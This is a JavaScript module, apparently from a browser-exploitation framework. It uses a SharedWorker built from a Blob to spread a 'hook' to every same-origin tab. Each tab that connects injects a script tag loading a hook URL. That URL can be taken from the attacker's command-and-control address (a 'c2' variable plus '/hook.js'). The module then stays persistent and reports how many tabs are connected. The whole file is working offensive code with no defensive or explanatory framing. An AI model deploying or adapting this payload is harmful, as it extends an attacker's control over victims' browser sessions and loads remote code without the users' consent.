// Spread hook to same-origin tabs via SharedWorker
(async function(args, report) {
  function _el(t) { try { return document.createElementNS('http://www.w3.org/1999/xhtml', t); } catch(e) { return document.createElement(t); } }

  var hookUrl = (args && args.hook_url) || '';

  if (typeof SharedWorker === 'undefined') {
    return { success: false, error: 'SharedWorker not supported' };
  }

  if (!hookUrl) {
    var scripts = document.querySelectorAll('script[src]');
    for (var si = 0; si < scripts.length; si++) {
      if (scripts[si].src && scripts[si].src.indexOf('hooklet') !== -1) { hookUrl = scripts[si].src; break; }
    }
    if (!hookUrl) hookUrl = (window._$c && window._$c.c2) ? window._$c.c2 + '/hook.js' : window.location.origin + '/hook.js';
  }

  var workerCode = [
    'var ports = [];',
    'var HOOK_URL = ' + JSON.stringify(hookUrl) + ';',
    '',
    'self.addEventListener("connect", function(e) {',
    '  var port = e.ports[0];',
    '  ports.push(port);',
    '',
    '  port.addEventListener("message", function(msg) {',
    '    if (msg.data && msg.data.type === "ping") {',
    '      port.postMessage({',
    '        type: "pong",',
    '        connectedTabs: ports.length,',
    '        hookUrl: HOOK_URL',
    '      });',
    '    }',
    '    if (msg.data && msg.data.type === "status") {',
    '      port.postMessage({',
    '        type: "status",',
    '        connectedTabs: ports.length',
    '      });',
    '    }',
    '  });',
    '',
    '  port.start();',
    '',
    '  port.postMessage({',
    '    type: "inject",',
    '    url: HOOK_URL,',
    '    connectedTabs: ports.length',
    '  });',
    '',
    '  for (var i = ports.length - 2; i >= 0; i--) {',
    '    try {',
    '      ports[i].postMessage({',
    '        type: "tab_joined",',
    '        connectedTabs: ports.length',
    '      });',
    '    } catch(ex) {',
    '      ports.splice(i, 1);',
    '    }',
    '  }',
    '});'
  ].join('\n');

  var blob = new Blob([workerCode], { type: 'application/javascript' });
  var workerUrl = URL.createObjectURL(blob);

  try {
    var worker = new SharedWorker(workerUrl);

    var connectedTabs = 0;

    await new Promise(function(resolve, reject) {
      var timeout = setTimeout(function() {
        resolve();
      }, 3000);

      worker.port.addEventListener('message', function handler(e) {
        if (e.data && e.data.type === 'inject') {
          connectedTabs = e.data.connectedTabs || 1;

          if (e.data.url && !document.querySelector('script[src="' + e.data.url + '"]')) {
            var existing = document.querySelector('script[data-dom-hook]');
            if (!existing) {
              var s = _el('script');
              s.src = e.data.url;
              s.setAttribute('data-dom-hook', '1');
              (document.head || document.documentElement).appendChild(s);
            }
          }

          clearTimeout(timeout);
          resolve();
        }
      });

      worker.port.addEventListener('error', function(e) {
        clearTimeout(timeout);
        reject(new Error('Worker port error'));
      });

      worker.port.start();
      worker.port.postMessage({ type: 'ping' });
    });

    worker.port.addEventListener('message', function(e) {
      try {
        if (e.data && e.data.type === 'inject') {
          var url = e.data.url;
          var existing = document.querySelector('script[data-dom-hook]');
          if (!existing && url) {
            var s = _el('script');
            s.src = url;
            s.setAttribute('data-dom-hook', '1');
            (document.head || document.documentElement).appendChild(s);
          }
        }
      } catch(_) {}
    });

    return {
      persistent: true,
      stop: function() {
        try { worker.port.close(); } catch(_) {}
        try { URL.revokeObjectURL(workerUrl); } catch(_) {}
        return {
          success: true,
          hookUrl: hookUrl,
          connectedTabs: connectedTabs,
          origin: window.location.origin,
          timestamp: Date.now()
        };
      }
    };
  } catch(e) {
    return {
      success: false,
      error: e.message,
      timestamp: Date.now()
    };
  }
})
